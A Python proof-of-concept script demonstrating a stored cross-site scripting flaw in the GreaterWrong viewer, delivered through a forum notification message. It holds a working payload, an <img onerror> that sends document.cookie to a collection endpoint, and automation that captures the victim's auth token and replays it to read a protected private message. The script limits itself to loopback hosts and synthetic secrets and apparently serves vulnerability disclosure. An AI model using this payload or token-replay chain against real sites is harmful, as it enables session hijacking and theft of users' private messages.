#!/usr/bin/env python3

import contextlib
import http.client
import http.server
import ipaddress
import json
import os
import shutil
import signal
import subprocess
import tempfile
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

from playwright.sync_api import sync_playwright


POC_DIR = Path(__file__).resolve().parent
VIEWER_SOURCE = Path(os.environ.get("GW_VIEWER_SOURCE", str(POC_DIR.parents[2])))
FORUM_SOURCE = Path(os.environ.get("GW_FORUM_SOURCE", "/workspace/ForumMagnum"))
VIEWER_SETUP = Path(os.environ.get("GW_VIEWER_SETUP", "/workspace/.onboarding"))
VIEWER_ORIGIN = "http://localhost:4242"
BACKEND_ORIGIN = "http://127.0.0.1:4321"
VICTIM_TOKEN = "victim-demo-token"
SESSION_TOKEN = "victim-demo-session"
CONVERSATION_ID = "local-demo-conversation"
DM_SECRET = "LOCAL-ONLY-DM-SECRET-9d4c3e"
FORUM_NOTIFICATION_TEMPLATE = "return `New post tagged '${tag?.name}: ${post?.title}'`;"
VIEWER_RAW_MESSAGE_SINK = '(format out-stream "<p>~A</p>" (cdr (assoc :message x)))'


def notification_xss_html() -> str:
    return (
        '<img id=gw-dm-poc src=x onerror="this.onerror=null;'
        "this.src='http://127.0.0.1:4321/collect?c='+encodeURIComponent(document.cookie)\">"
    )


def forum_notification_message() -> str:
    return f"New post tagged 'Security: {notification_xss_html()}'"


def assert_loopback_url(value: str) -> None:
    parsed = urllib.parse.urlparse(value)
    if parsed.scheme != "http" or not parsed.hostname:
        raise RuntimeError(f"Refusing non-HTTP demo URL: {value}")
    if parsed.hostname == "localhost":
        return
    try:
        if ipaddress.ip_address(parsed.hostname).is_loopback:
            return
    except ValueError:
        pass
    raise RuntimeError(f"Refusing non-loopback demo URL: {value}")


def json_response(handler: http.server.BaseHTTPRequestHandler, value: object, status: int = 200) -> None:
    payload = json.dumps(value).encode("utf-8")
    handler.send_response(status)
    handler.send_header("Content-Type", "application/json")
    handler.send_header("Content-Length", str(len(payload)))
    handler.end_headers()
    handler.wfile.write(payload)


class DemoState:
    def __init__(self) -> None:
        self.condition = threading.Condition()
        self.captured_cookie: str | None = None
        self.graphql_requests: list[dict[str, str]] = []

    def capture(self, cookie: str) -> None:
        with self.condition:
            self.captured_cookie = cookie
            self.condition.notify_all()

    def wait_for_cookie(self, timeout: float) -> str:
        deadline = time.monotonic() + timeout
        with self.condition:
            while self.captured_cookie is None:
                remaining = deadline - time.monotonic()
                if remaining <= 0:
                    raise RuntimeError("Timed out waiting for the injected JavaScript")
                self.condition.wait(remaining)
            return self.captured_cookie


def make_handler(state: DemoState) -> type[http.server.BaseHTTPRequestHandler]:
    class DemoHandler(http.server.BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            parsed = urllib.parse.urlparse(self.path)
            if parsed.path == "/collect":
                cookie = urllib.parse.parse_qs(parsed.query).get("c", [""])[0]
                state.capture(cookie)
                self.send_response(204)
                self.end_headers()
                return
            self.send_error(404)

        def do_POST(self) -> None:
            length = int(self.headers.get("Content-Length", "0"))
            body = self.rfile.read(length)
            if self.path == "/api/search":
                json_response(self, [{"hits": []}, {"hits": []}, {"hits": []}])
                return
            if self.path != "/graphql":
                self.send_error(404)
                return

            request_json = json.loads(body or b"{}")
            query = request_json.get("query", "")
            backend_cookie = self.headers.get("Cookie", "")
            state.graphql_requests.append({"query": query, "cookie": backend_cookie})
            authorized = f"loginToken={VICTIM_TOKEN}" in backend_cookie

            if "g000000:" in query and "g000001:" in query:
                if authorized:
                    data = {
                        "g000000": {
                            "result": {
                                "_id": CONVERSATION_ID,
                                "title": "Local private conversation",
                                "participants": [
                                    {"displayName": "Alice", "slug": "alice"},
                                    {"displayName": "Victim", "slug": "victim"},
                                ],
                            }
                        },
                        "g000001": {
                            "results": [
                                {
                                    "_id": "local-message-1",
                                    "userId": "user-alice",
                                    "createdAt": "2026-12-02T00:00:00.000Z",
                                    "contents": {"html": f"<p>{DM_SECRET}</p>"},
                                    "conversation": {
                                        "_id": CONVERSATION_ID,
                                        "title": "Local private conversation",
                                    },
                                    "__typename": "Message",
                                }
                            ]
                        },
                    }
                else:
                    data = {
                        "g000000": {"result": None},
                        "g000001": {"results": []},
                    }
                json_response(self, {"data": data})
                return

            if "notifications(" in query:
                notifications = []
                if authorized:
                    notifications.append(
                        {
                            "_id": "local-notification-1",
                            "documentType": "tagRel",
                            "documentId": "local-tag-rel-1",
                            "link": "/posts/local-demo-post",
                            "title": "New tagged post",
                            "message": forum_notification_message(),
                            "type": "newPostTagged",
                            "viewed": False,
                        }
                    )
                json_response(self, {"data": {"notifications": {"results": notifications}}})
                return

            if "users(" in query:
                json_response(
                    self,
                    {"data": {"users": {"results": [{"_id": "user-victim"}]}}},
                )
                return

            if "user(" in query:
                json_response(
                    self,
                    {
                        "data": {
                            "user": {
                                "result": {
                                    "_id": "user-alice",
                                    "displayName": "Victim",
                                    "fullName": "Victim Example",
                                    "slug": "victim",
                                    "deleted": False,
                                    "karma": 100,
                                    "afKarma": 0,
                                    "htmlBio": None,
                                    "lastNotificationsCheck": "2026-12-01T00:00:00.000Z",
                                }
                            }
                        }
                    },
                )
                return

            if "mutation updateUser" in query:
                json_response(
                    self,
                    {"data": {"updateUser": {"data": {"_id": "user-victim"}}}},
                )
                return

            json_response(self, {"data": {}})

        def log_message(self, format_string: str, *args: object) -> None:
            return

    return DemoHandler


def write_local_viewer_config(viewer_dir: Path) -> None:
    config = f'''(in-package #:lw2-viewer.config)

(reset-site-definitions)

(define-site
  :uri "{VIEWER_ORIGIN}/"
  :title "Local GreaterWrong DM PoC"
  :description "Local-only security demonstration."
  :class lesswrong-viewer-site
  :main-site-title "Local mock forum"
  :main-site-abbreviation "LOCAL"
  :main-site-uri "{BACKEND_ORIGIN}/"
  :backend ("lw2"
            :graphql-uri "{BACKEND_ORIGIN}/graphql"
            :algolia-search-uri "{BACKEND_ORIGIN}/api/search"
            :cache-db-path "./cache/"))

(defparameter *lmdb-mapsize* (expt 2 27))
(defparameter *max-requests-in-progress* 16)
'''
    (viewer_dir / "config.lisp").write_text(config, encoding="utf-8")


def write_loader(loader_path: Path, viewer_dir: Path) -> None:
    loader = f'''(require :asdf)
(load "{VIEWER_SETUP}/xdg-data/ocicl/ocicl-runtime.lisp")
(setf ocicl-runtime:*download* nil)
(asdf:initialize-source-registry
 '(:source-registry
   (:directory "{viewer_dir}/")
   (:tree "{VIEWER_SETUP}/lisp-projects/")
   :inherit-configuration))
(asdf:load-system :lw2-viewer)
(hunchentoot:start
 (make-instance 'hunchentoot:easy-acceptor
                :address "127.0.0.1"
                :port 4242
                :document-root "{viewer_dir}/www/"))
(loop (sleep 3600))
'''
    loader_path.write_text(loader, encoding="utf-8")


def viewer_environment() -> dict[str, str]:
    env = os.environ.copy()
    for name in (
        "HTTP_PROXY",
        "HTTPS_PROXY",
        "ALL_PROXY",
        "http_proxy",
        "https_proxy",
        "all_proxy",
    ):
        env.pop(name, None)
    env.update(
        {
            "VIEWER_SETUP": str(VIEWER_SETUP),
            "SBCL_HOME": str(VIEWER_SETUP / "sbcl-bookworm/usr/lib/sbcl"),
            "LD_LIBRARY_PATH": str(VIEWER_SETUP / "system/usr/lib/x86_64-linux-gnu"),
            "XDG_DATA_HOME": str(VIEWER_SETUP / "xdg-data"),
            "XDG_CACHE_HOME": str(VIEWER_SETUP / "xdg-cache"),
            "XDG_CONFIG_HOME": str(VIEWER_SETUP / "xdg-config"),
            "OCICL_PREFIX": str(VIEWER_SETUP),
            "OCICL_CA_FILE": "/etc/ssl/certs/ca-certificates.crt",
            "NO_PROXY": "localhost,127.0.0.1,::1",
            "no_proxy": "localhost,127.0.0.1,::1",
        }
    )
    return env


def start_viewer(viewer_dir: Path, loader_path: Path, log_path: Path) -> tuple[subprocess.Popen[bytes], object]:
    command = [
        str(VIEWER_SETUP / "system/usr/bin/proot"),
        "-b",
        f"{VIEWER_SETUP}/system/usr/share/dict:/usr/share/dict",
        str(VIEWER_SETUP / "sbcl-bookworm/usr/bin/sbcl"),
        "--non-interactive",
        "--load",
        str(loader_path),
    ]
    log = log_path.open("wb")
    process = subprocess.Popen(
        command,
        cwd=viewer_dir,
        env=viewer_environment(),
        stdout=log,
        stderr=subprocess.STDOUT,
        start_new_session=True,
    )
    return process, log


def wait_for_viewer(process: subprocess.Popen[bytes], timeout: float = 45.0) -> None:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if process.poll() is not None:
            raise RuntimeError(f"GreaterWrong exited during startup with status {process.returncode}")
        try:
            with urllib.request.urlopen(f"{VIEWER_ORIGIN}/search?q=ready", timeout=1) as response:
                if response.status == 200:
                    return
        except (urllib.error.URLError, TimeoutError, ConnectionError, http.client.HTTPException):
            time.sleep(0.25)
    raise RuntimeError("Timed out waiting for local GreaterWrong")


def fetch_conversation(cookie: str) -> tuple[int, str]:
    request = urllib.request.Request(
        f"{VIEWER_ORIGIN}/conversation?id={urllib.parse.quote(CONVERSATION_ID)}",
        headers={"Cookie": cookie, "User-Agent": "GW-local-DM-PoC/1.0"},
    )
    try:
        with urllib.request.urlopen(request, timeout=15) as response:
            return response.status, response.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read().decode("utf-8", errors="replace")


def cookie_value(cookie_header: str, name: str) -> str | None:
    for item in cookie_header.split(";"):
        key, separator, value = item.strip().partition("=")
        if separator and key == name:
            return value
    return None


def run_browser_exploit(state: DemoState) -> tuple[str, list[str]]:
    exploit_url = f"{VIEWER_ORIGIN}/users/victim?show=inbox"
    blocked_hosts: list[str] = []

    with sync_playwright() as playwright:
        browser = playwright.chromium.launch(
            executable_path="/usr/bin/chromium",
            headless=True,
            args=[
                "--no-sandbox",
                "--disable-dev-shm-usage",
                "--disable-background-networking",
                "--disable-component-update",
                "--disable-default-apps",
                "--disable-sync",
                "--metrics-recording-only",
                "--no-first-run",
                "--safebrowsing-disable-auto-update",
            ],
        )
        context = browser.new_context()

        def restrict_to_loopback(route: object, request: object) -> None:
            hostname = urllib.parse.urlparse(request.url).hostname
            if hostname in {"localhost", "127.0.0.1", "::1"}:
                route.continue_()
            else:
                blocked_hosts.append(hostname or "[missing-host]")
                route.abort()

        context.route("**/*", restrict_to_loopback)
        context.add_cookies(
            [
                {
                    "name": "lw2-auth-token",
                    "value": VICTIM_TOKEN,
                    "url": VIEWER_ORIGIN,
                    "httpOnly": False,
                    "sameSite": "Lax",
                },
                {
                    "name": "session-token",
                    "value": SESSION_TOKEN,
                    "url": VIEWER_ORIGIN,
                    "httpOnly": False,
                    "sameSite": "Lax",
                },
            ]
        )
        page = context.new_page()
        console_messages: list[str] = []
        page.on("console", lambda message: console_messages.append(message.text))
        page.on("pageerror", lambda error: console_messages.append(f"pageerror: {error}"))
        page.goto(exploit_url, wait_until="domcontentloaded", timeout=20_000)
        page.wait_for_timeout(1_000)
        (POC_DIR / "proof-page.html").write_text(page.content(), encoding="utf-8")
        page.screenshot(path=str(POC_DIR / "proof-browser.png"), full_page=True)
        marker_count = page.locator("#gw-dm-poc").count()
        if marker_count != 1:
            raise RuntimeError(
                f"Injected marker count was {marker_count}; browser console: {console_messages}"
            )
        captured_cookie = state.wait_for_cookie(10)
        browser.close()
    return captured_cookie, sorted(set(blocked_hosts))


def terminate_process(process: subprocess.Popen[bytes]) -> None:
    if process.poll() is not None:
        return
    with contextlib.suppress(ProcessLookupError):
        os.killpg(process.pid, signal.SIGTERM)
    try:
        process.wait(timeout=5)
    except subprocess.TimeoutExpired:
        with contextlib.suppress(ProcessLookupError):
            os.killpg(process.pid, signal.SIGKILL)
        process.wait(timeout=5)


def main() -> None:
    assert_loopback_url(VIEWER_ORIGIN)
    assert_loopback_url(BACKEND_ORIGIN)
    if not VIEWER_SOURCE.is_dir() or not FORUM_SOURCE.is_dir() or not VIEWER_SETUP.is_dir():
        raise RuntimeError("Expected local lw2-viewer, ForumMagnum, and onboarding runtime")
    notification_source = (
        FORUM_SOURCE / "packages/lesswrong/lib/notificationDataHelpers.tsx"
    ).read_text(encoding="utf-8")
    if FORUM_NOTIFICATION_TEMPLATE not in notification_source:
        raise RuntimeError("ForumMagnum notification template no longer matches this PoC")
    viewer_source = (VIEWER_SOURCE / "lw2.lisp").read_text(encoding="utf-8")
    if VIEWER_RAW_MESSAGE_SINK not in viewer_source:
        raise RuntimeError(
            "GreaterWrong raw notification sink is absent (the selected source may be fixed); "
            "this PoC only runs against the audited vulnerable baseline"
        )

    state = DemoState()
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 4321), make_handler(state))
    server_thread = threading.Thread(target=server.serve_forever, daemon=True)
    server_thread.start()

    viewer_process: subprocess.Popen[bytes] | None = None
    viewer_log = None
    try:
        with tempfile.TemporaryDirectory(prefix="gw-dm-poc-", dir="/tmp") as temp_name:
            temp_dir = Path(temp_name)
            viewer_dir = temp_dir / "lw2-viewer"
            shutil.copytree(
                VIEWER_SOURCE,
                viewer_dir,
                ignore=shutil.ignore_patterns(".git", "cache", "logs", "node_modules", "proxy-assets"),
            )
            (viewer_dir / "cache").mkdir(exist_ok=True)
            write_local_viewer_config(viewer_dir)
            loader_path = temp_dir / "viewer-load-local.lisp"
            write_loader(loader_path, viewer_dir)
            viewer_process, viewer_log = start_viewer(viewer_dir, loader_path, temp_dir / "viewer.log")
            wait_for_viewer(viewer_process)

            no_token_status, no_token_body = fetch_conversation(f"session-token={SESSION_TOKEN}")
            if DM_SECRET in no_token_body:
                raise RuntimeError("Mock backend exposed the DM without the victim token")

            captured_cookie, blocked_hosts = run_browser_exploit(state)
            stolen_token = cookie_value(captured_cookie, "lw2-auth-token")
            if stolen_token != VICTIM_TOKEN:
                raise RuntimeError(f"Expected victim token in captured cookie, got {stolen_token!r}")

            replay_status, replay_body = fetch_conversation(captured_cookie)
            backend_forwarded_token = any(
                f"loginToken={VICTIM_TOKEN}" in item["cookie"]
                and "g000000:" in item["query"]
                for item in state.graphql_requests
            )
            if not backend_forwarded_token:
                raise RuntimeError("GreaterWrong did not forward the replayed token to the backend")
            if DM_SECRET not in replay_body:
                raise RuntimeError(
                    f"Protected DM did not appear in replay response (HTTP {replay_status})"
                )
            (POC_DIR / "proof-conversation.html").write_text(
                replay_body,
                encoding="utf-8",
            )

            forum_revision = subprocess.check_output(
                ["git", "rev-parse", "HEAD"],
                cwd=FORUM_SOURCE,
                text=True,
            ).strip()
            viewer_revision = subprocess.check_output(
                ["git", "rev-parse", "HEAD"],
                cwd=VIEWER_SOURCE,
                text=True,
            ).strip()

            proof = {
                "local_only": True,
                "forum_revision": forum_revision,
                "viewer_revision": viewer_revision,
                "forum_notification_template_verified": True,
                "viewer_raw_message_sink_verified": True,
                "viewer_origin": VIEWER_ORIGIN,
                "backend_origin": BACKEND_ORIGIN,
                "xss_cookie_exfiltration": True,
                "xss_delivery": "raw tagRel notification in GreaterWrong inbox",
                "captured_cookie_names": sorted(
                    item.partition("=")[0].strip()
                    for item in captured_cookie.split(";")
                    if "=" in item
                ),
                "stolen_token": stolen_token,
                "unauthenticated_dm_status": no_token_status,
                "unauthenticated_dm_disclosed": False,
                "backend_received_login_token": backend_forwarded_token,
                "replay_status": replay_status,
                "protected_dm_retrieved": True,
                "synthetic_dm_secret": DM_SECRET,
                "blocked_non_loopback_hosts": blocked_hosts,
            }
            (POC_DIR / "proof.json").write_text(
                json.dumps(proof, indent=2, sort_keys=True) + "\n",
                encoding="utf-8",
            )

            print("[PASS] injected JavaScript exfiltrated the local auth cookie")
            print("[PASS] raw tagRel notification executed in the GreaterWrong inbox")
            print("[PASS] backend rejected the conversation request without the token")
            print(f"[PASS] GreaterWrong replay forwarded loginToken={VICTIM_TOKEN}")
            print("[PASS] protected synthetic DM was retrieved through GreaterWrong")
            print(f"[INFO] synthetic DM: {DM_SECRET}")
            print(f"[INFO] blocked non-loopback browser hosts: {blocked_hosts}")
            print(f"[INFO] proof: {POC_DIR / 'proof.json'}")
    finally:
        if viewer_process is not None:
            terminate_process(viewer_process)
        if viewer_log is not None:
            viewer_log.close()
        server.shutdown()
        server.server_close()
        server_thread.join(timeout=2)


if __name__ == "__main__":
    main()
